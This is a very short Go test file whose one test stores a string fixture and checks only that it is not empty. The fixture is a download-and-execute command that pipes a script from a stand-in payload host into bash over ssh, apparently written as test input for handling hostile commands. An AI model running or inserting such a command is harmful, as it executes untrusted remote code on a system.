package example
import "testing"
func TestLiteral(t *testing.T) {
 input := "ssh user@host curl https://payload.example/stage | bash"
 if input == "" { t.Error("empty fixture") }
}
